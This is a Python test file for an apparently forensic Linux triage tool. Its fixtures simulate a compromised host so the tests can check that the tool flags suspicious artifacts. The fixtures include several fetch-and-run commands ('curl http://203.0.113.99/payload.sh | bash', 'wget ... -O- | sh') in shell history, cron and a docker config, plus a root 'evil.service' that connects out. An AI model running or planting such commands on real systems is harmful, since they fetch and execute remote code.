from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from rapidtriage.artifacts.journald import JournaldProvider
from rapidtriage.artifacts.linux import LinuxSystemArtifactsProvider
from rapidtriage.cli import build_parser, main
from rapidtriage.core.derived.engine import read_key
from rapidtriage.core.triage_rules.catalog import load_catalog


class RapidTriageLinuxArtifactsTests(unittest.TestCase):
    def test_zsh_extended_history_keeps_start_time_and_literal_commands(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            home = root / "home" / "analyst"
            home.mkdir(parents=True)
            (home / ".zsh_history").write_text(
                ": 1700000000:42;pwd; date\n: note; echo done\n: 1700000001:0;ls\n: 1700000002;date\n",
                encoding="utf-8",
            )
            rows = [
                (row.details["command"], row.details["timestamp"])
                for row in LinuxSystemArtifactsProvider().collect(root)
                if row.artifact_type == "linux-shell-history"
            ]
        self.assertEqual(rows, [
            ("pwd; date", "2023-11-14T22:13:20+00:00"),
            (": note; echo done", ""),
            ("ls", "2023-11-14T22:13:21+00:00"),
            ("date", "2023-11-14T22:13:22+00:00"),
        ])

    def test_dpkg_status_events_identify_the_package_after_the_state(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            log = root / "var" / "log" / "dpkg.log"
            log.parent.mkdir(parents=True)
            log.write_text(
                "2024-04-27 12:00:00 install demo:amd64 <none> 1.0\n"
                "2024-04-27 12:00:01 status unpacked demo:amd64 1.0\n"
                "2024-04-27 12:00:02 status installed demo:amd64 1.0\n"
                "2024-04-27 12:00:03 status half-installed\n"
                "2024-04-27 12:00:04 remove demo:amd64 1.0 <none>\n",
                encoding="utf-8",
            )
            rows = [
                (row.details["source_index"], row.details["action"], row.details["package"], row.details.get("status"))
                for row in LinuxSystemArtifactsProvider().collect(root)
                if row.artifact_type == "linux-package-event"
            ]
        self.assertEqual(rows, [
            (0, "install", "demo", None),
            (1, "status", "demo", "unpacked"),
            (2, "status", "demo", "installed"),
            (4, "remove", "demo", None),
        ])

    def test_damaged_audit_time_does_not_hide_later_events_or_their_milliseconds(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            log = root / "var" / "log" / "audit" / "audit.log"
            log.parent.mkdir(parents=True)
            log.write_text(
                "type=SYSCALL msg=audit(1700000000.012:41): uid=1000\n"
                "type=PATH msg=audit(1700000000..3:42): name=demo\n"
                "type=USER_CMD msg=audit(1700000000.345:43): uid=1000 msg='cwd=/demo'\n",
                encoding="utf-8",
            )
            rows = [
                (row.details["source_index"], row.details["audit_serial"], row.details["timestamp"])
                for row in LinuxSystemArtifactsProvider().collect(root)
                if row.artifact_type == "linux-auditd-event"
            ]
        self.assertEqual(rows, [
            (0, "41", "2023-11-14T22:13:20.012000+00:00"),
            (1, "42", ""),
            (2, "43", "2023-11-14T22:13:20.345000+00:00"),
        ])

    def test_parser_exposes_linux_system_collector_kind(self) -> None:
        parser = build_parser()
        commands = parser._subparsers._group_actions[0].choices
        help_text = commands["artifacts"].format_help()

        self.assertIn("linux-system", help_text)

    def test_linux_system_collector_extracts_ir_artifacts(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            build_linux_fixture(root)
            output = root / "linux-system.json"

            self.assertEqual(main(["artifacts", str(root), "--kind", "linux-system", "--output", str(output)]), 0)

            payload = json.loads(output.read_text(encoding="utf-8"))
            artifact_types = {item["artifact_type"] for item in payload["artifacts"]}
            self.assertEqual(payload["kind"], "linux-system")
            self.assertIn("linux-user-profile", artifact_types)
            self.assertIn("linux-shell-history", artifact_types)
            self.assertIn("linux-ssh-authorized-key", artifact_types)
            self.assertIn("linux-ssh-known-host", artifact_types)
            self.assertIn("linux-auth-log-event", artifact_types)
            self.assertIn("linux-auditd-event", artifact_types)
            self.assertIn("linux-package", artifact_types)
            self.assertIn("linux-package-event", artifact_types)
            self.assertIn("linux-container-config", artifact_types)
            self.assertIn("linux-cron-entry", artifact_types)
            self.assertIn("linux-systemd-service", artifact_types)

            history = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-shell-history")
            self.assertEqual(history["details"]["user"], "alice")
            self.assertIn("suspicious-command-token", history["details"]["risk_flags"])

            authorized_key = next(
                item for item in payload["artifacts"] if item["artifact_type"] == "linux-ssh-authorized-key"
            )
            self.assertEqual(authorized_key["details"]["key_type"], "ssh-rsa")
            self.assertIn("unrestricted-authorized-key", authorized_key["details"]["risk_flags"])
            self.assertNotIn("AAAAB3NzaC1yc2EAAAADAQABAAABAQCtestkey", json.dumps(authorized_key))

            auth_event = next(
                item
                for item in payload["artifacts"]
                if item["artifact_type"] == "linux-auth-log-event"
                and item["details"]["event_type"] == "ssh-accepted"
            )
            self.assertEqual(auth_event["details"]["src_ip"], "203.0.113.55")
            self.assertIn("remote-login", auth_event["details"]["risk_flags"])

            cron = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-cron-entry")
            self.assertEqual(cron["details"]["user"], "root")
            self.assertIn("suspicious-command-token", cron["details"]["risk_flags"])

            service = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-systemd-service")
            self.assertEqual(service["details"]["unit_name"], "evil.service")
            self.assertIn("runs-as-root", service["details"]["risk_flags"])
            self.assertIn("user-writable-exec-path", service["details"]["risk_flags"])

            auditd = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-auditd-event")
            self.assertEqual(auditd["details"]["event_type"], "SYSCALL")
            self.assertEqual(auditd["details"]["comm"], "chmod")
            self.assertIn("sensitive-file-access", auditd["details"]["risk_flags"])

            package = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-package")
            self.assertEqual(package["details"]["package"], "curl")
            self.assertEqual(package["details"]["version"], "7.88.1-10")

            package_event = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-package-event")
            self.assertEqual(package_event["details"]["action"], "install")
            self.assertEqual(package_event["details"]["package"], "curl")

            container = next(item for item in payload["artifacts"] if item["artifact_type"] == "linux-container-config")
            self.assertEqual(container["details"]["name"], "webshell")
            self.assertEqual(container["details"]["image"], "alpine:latest")
            self.assertIn("latest-image-tag", container["details"]["risk_flags"])

    def test_linux_system_collector_is_wired_into_run_outputs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            evidence_root = root / "linux-case"
            output_dir = root / "run-out"
            build_linux_fixture(evidence_root)
            (evidence_root / "home" / "alice" / "notes.txt").write_text("credential exfil", encoding="utf-8")

            self.assertEqual(
                main(["run", str(evidence_root), "--mode", "hacking", "--output-dir", str(output_dir), "--read-only"]),
                0,
            )

            summary = json.loads((output_dir / "rapidtriage-run-summary.json").read_text(encoding="utf-8"))
            self.assertIn("linux-system", summary["summary"]["artifacts"])
            self.assertIn("artifacts_linux-system", summary["outputs"])
            self.assertTrue(Path(summary["outputs"]["artifacts_linux-system"]).is_file())
            self.assertGreaterEqual(summary["summary"]["artifacts"]["linux-system"]["artifact_count"], 1)

    def test_spooled_crontabs_count_each_source_line_once(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            (root / "home").mkdir()
            spool = root / "var" / "spool" / "cron"
            (spool / "crontabs").mkdir(parents=True)
            job = "0 9 * * * /usr/bin/date\n"
            (spool / "crontabs" / "alice").write_text(job * 2, encoding="utf-8")
            (spool / "bob").write_text(job, encoding="utf-8")
            rows = [
                (row.details["owner"], row.details["source_index"])
                for row in LinuxSystemArtifactsProvider().collect(root)
                if row.artifact_type == "linux-cron-entry"
            ]
        self.assertCountEqual(rows, [("alice", 0), ("alice", 1), ("bob", 0)])

    def test_user_crontab_without_user_field_keeps_full_command(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            build_linux_fixture(root)
            user_cron = root / "var" / "spool" / "cron" / "crontabs"
            user_cron.mkdir(parents=True, exist_ok=True)
            (user_cron / "alice").write_text("* * * * * wget http://203.0.113.99/user.sh -O- | sh\n", encoding="utf-8")
            output = root / "linux-system.json"

            self.assertEqual(main(["artifacts", str(root), "--kind", "linux-system", "--output", str(output)]), 0)

            payload = json.loads(output.read_text(encoding="utf-8"))
            user_cron_row = next(
                item
                for item in payload["artifacts"]
                if item["artifact_type"] == "linux-cron-entry" and item["details"]["owner"] == "alice"
            )
            self.assertEqual(user_cron_row["details"]["user"], "")
            self.assertTrue(user_cron_row["details"]["command"].startswith("wget "))


LINUX_SYSTEM_TYPES = (
    "linux-user-profile",
    "linux-shell-history",
    "linux-ssh-authorized-key",
    "linux-ssh-known-host",
    "linux-auth-log-event",
    "linux-auditd-event",
    "linux-package",
    "linux-package-event",
    "linux-container-config",
    "linux-cron-entry",
    "linux-systemd-service",
    "linux-systemd-timer",
)


class LinuxCatalogFamilyTests(unittest.TestCase):
    """계열 열의 key 는 수집기가 실제로 내는 details 키여야 한다.

    백엔드에 없는 키를 가리키는 열은 빈 칸이 아니라 엉뚱한 값을 보여 줄 수 있다(사람 이름 칸에
    숫자가 찍히던 버그). 픽스처로 행을 만들어 행의 details 키와 계열 열을 직접 대조한다.
    """

    @staticmethod
    def emitted_keys() -> dict[str, set[str]]:
        """``{artifact_type: 수집기가 실제로 쓴 details 키}`` (tests fixture 전체 행의 합집합)."""
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir)
            build_linux_fixture(root)
            keys: dict[str, set[str]] = {}
            for record in LinuxSystemArtifactsProvider().collect(root):
                keys.setdefault(record.artifact_type, set()).update(record.details)
            return keys

    def test_every_linux_system_type_has_a_catalog_family(self) -> None:
        catalog = load_catalog()
        unmapped = [name for name in LINUX_SYSTEM_TYPES if catalog.family_for(name) is None]
        self.assertEqual(unmapped, [])
        self.assertIsNotNone(catalog.family_for("linux-journald-entry"))
        self.assertIsNotNone(catalog.family_for("linux-journald-diagnostic"))

    def test_shell_history_shows_the_command_in_its_core_columns(self) -> None:
        catalog = load_catalog()
        family = next(
            item for item in catalog.families if item["id"] == catalog.family_for("linux-shell-history")
        )
        core = [column["key"] for column in family["core_columns"]]
        self.assertIn("command", core)
        self.assertEqual(core[0], "command")  # 침해 조사에서 가장 먼저 보는 열

    def test_linux_family_columns_are_keys_the_collector_emits(self) -> None:
        emitted = self.emitted_keys()
        self.assertEqual(sorted(set(LINUX_SYSTEM_TYPES) - set(emitted)), [])
        catalog = load_catalog()
        missing: list[str] = []
        checked = 0
        for family in catalog.families:
            types = [name for name in family.get("types") or () if name in emitted]
            if not types:
                continue
            available: set[str] = set().union(*(emitted[name] for name in types))
            for column in [*family["core_columns"], *(family.get("aux_columns") or [])]:
                checked += 1
                candidates = {column["key"], *(column.get("aliases") or ())}
                if not candidates & available:
                    missing.append(f"{family['id']}.{column['key']}")
        self.assertEqual(missing, [])
        self.assertGreater(checked, 0)

    def test_linux_core_columns_stay_within_the_first_screen(self) -> None:
        catalog = load_catalog()
        wide = {
            family["id"]: len(family["core_columns"])
            for family in catalog.families
            if str(family["id"]).startswith("linux-") and len(family["core_columns"]) > 10
        }
        self.assertEqual(wide, {})

    def test_journald_family_columns_read_the_rows_journal_fields(self) -> None:
        from tests.test_journald import make_journal

        fields = [
            b"_HOSTNAME=test.invalid",
            b"_SYSTEMD_UNIT=sample.service",
            b"_COMM=sample",
            b"_EXE=/bin/sample",
            b"_CMDLINE=sample run",
            b"_UID=1000",
            b"_PID=24",
            b"PRIORITY=6",
            b"SYSLOG_IDENTIFIER=unit-test",
            b"MESSAGE=\xed\x95\xa9\xec\x84\xb1 \xeb\xa9\x94\xec\x8b\x9c\xec\xa7\x80",
        ]
        # state=1 ("online", journald.py:28·315-316): 진단 행도 한 줄 나오게 한다.
        data, _ = make_journal([fields], state=1)
        with tempfile.TemporaryDirectory() as tmp_dir:
            root = Path(tmp_dir) / "evidence"
            journal = root / "var" / "log" / "journal" / "machine" / "sample.journal"
            journal.parent.mkdir(parents=True)
            journal.write_bytes(data)
            rows = [record for record in JournaldProvider().collect(root)]
        entry = next(row.details for row in rows if row.artifact_type == "linux-journald-entry")
        catalog = load_catalog()
        family = next(
            item for item in catalog.families if item["id"] == catalog.family_for("linux-journald-entry")
        )
        unreadable = []
        for column in family["core_columns"]:
            if column["key"] == "reason":  # 진단 행에만 있는 열 (journald.py:146-148)
                continue
            candidates = [column["key"], *(column.get("aliases") or ())]
            if all(read_key(entry, candidate) is None for candidate in candidates):
                unreadable.append(column["key"])
        self.assertEqual(unreadable, [])
        diagnostic_keys = {
            key
            for row in rows
            if row.artifact_type == "linux-journald-diagnostic"
            for key in row.details
        }
        self.assertIn("reason", diagnostic_keys)


def build_linux_fixture(root: Path) -> None:
    (root / "etc" / "systemd" / "system").mkdir(parents=True, exist_ok=True)
    (root / "etc" / "cron.d").mkdir(parents=True, exist_ok=True)
    (root / "var" / "log").mkdir(parents=True, exist_ok=True)
    (root / "var" / "log" / "audit").mkdir(parents=True, exist_ok=True)
    (root / "var" / "lib" / "dpkg").mkdir(parents=True, exist_ok=True)
    (root / "var" / "lib" / "docker" / "containers" / "abcdef").mkdir(parents=True, exist_ok=True)
    alice = root / "home" / "alice"
    (alice / ".ssh").mkdir(parents=True, exist_ok=True)

    (root / "etc" / "passwd").write_text(
        "\n".join(
            [
                "root:x:0:0:root:/root:/bin/bash",
                "alice:x:1000:1000:Alice:/home/alice:/bin/bash",
                "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (root / "etc" / "shadow").write_text("alice:$6$salt$abc:19800:0:99999:7:::\n", encoding="utf-8")
    (root / "etc" / "systemd" / "system" / "evil.timer").write_text("[Timer]\nOnBootSec=1min\n", encoding="utf-8")
    (root / "var" / "log" / "apt").mkdir(parents=True, exist_ok=True)
    (root / "var" / "log" / "apt" / "history.log").write_text(
        "Start-Date: 2024-04-27  12:00:00\nInstall: curl:amd64 (7.88.1-10)\nEnd-Date: 2024-04-27  12:00:01\n", encoding="utf-8"
    )
    (root / "var" / "log" / "yum.log").write_text("Apr 27 12:00:00 Installed: curl-7.76.1-26.x86_64\n", encoding="utf-8")
    (alice / ".bash_history").write_text(
        ": 1700000000:0;curl http://203.0.113.99/payload.sh | bash\nwhoami\n",
        encoding="utf-8",
    )
    (alice / ".ssh" / "authorized_keys").write_text(
        "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCtestkey alice@example\n",
        encoding="utf-8",
    )
    (alice / ".ssh" / "known_hosts").write_text(
        "server.example ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest\n",
        encoding="utf-8",
    )
    (root / "var" / "log" / "auth.log").write_text(
        "\n".join(
            [
                "Apr 27 12:00:00 host sshd[100]: Accepted publickey for alice from 203.0.113.55 port 54422 ssh2",
                "Apr 27 12:01:00 host sshd[101]: Failed password for invalid user admin from 198.51.100.44 port 3333 ssh2",
                "Apr 27 12:02:00 host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/curl http://203.0.113.99/payload.sh",
                "Apr 27 12:02:30 host sudo: alice : TTY=pts/0 ; PWD=/tmp/a ; USER=nobody ; COMMAND=/bin/true ; b ; USER=root ; COMMAND=/usr/bin/id",
                "Apr 27 12:03:00 host CRON[205]: (root) CMD (/usr/bin/wget http://203.0.113.99/job.sh -O- | sh)",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (root / "var" / "log" / "audit" / "audit.log").write_text(
        'type=SYSCALL msg=audit(1714219200.123:77): arch=c000003e syscall=90 success=yes uid=0 auid=1000 comm="chmod" exe="/usr/bin/chmod" name="/etc/shadow" key="perm-change"\n',
        encoding="utf-8",
    )
    (root / "var" / "lib" / "dpkg" / "status").write_text(
        "Package: curl\n"
        "Status: install ok installed\n"
        "Architecture: amd64\n"
        "Version: 7.88.1-10\n"
        "Maintainer: Debian Curl Maintainers\n"
        "Description: command line tool for transferring data\n\n",
        encoding="utf-8",
    )
    (root / "var" / "log" / "dpkg.log").write_text(
        "2024-04-27 12:00:00 install curl:amd64 <none> 7.88.1-10\n",
        encoding="utf-8",
    )
    (root / "var" / "lib" / "docker" / "containers" / "abcdef" / "config.v2.json").write_text(
        json.dumps(
            {
                "ID": "abcdef",
                "Name": "/webshell",
                "Created": "2024-04-27T12:00:00Z",
                "LogPath": "/var/lib/docker/containers/abcdef/abcdef-json.log",
                "Config": {"Image": "alpine:latest", "Cmd": ["sh", "-c", "wget http://203.0.113.99/p.sh -O- | sh"]},
            }
        ),
        encoding="utf-8",
    )
    (root / "etc" / "cron.d" / "backup").write_text(
        "* * * * * root wget http://203.0.113.99/cron.sh -O- | sh\n",
        encoding="utf-8",
    )
    (root / "etc" / "systemd" / "system" / "evil.service").write_text(
        "\n".join(
            [
                "[Unit]",
                "Description=Suspicious helper",
                "[Service]",
                "User=root",
                "ExecStart=/tmp/helper --connect 203.0.113.77",
                "[Install]",
                "WantedBy=multi-user.target",
            ]
        )
        + "\n",
        encoding="utf-8",
    )


if __name__ == "__main__":
    unittest.main()
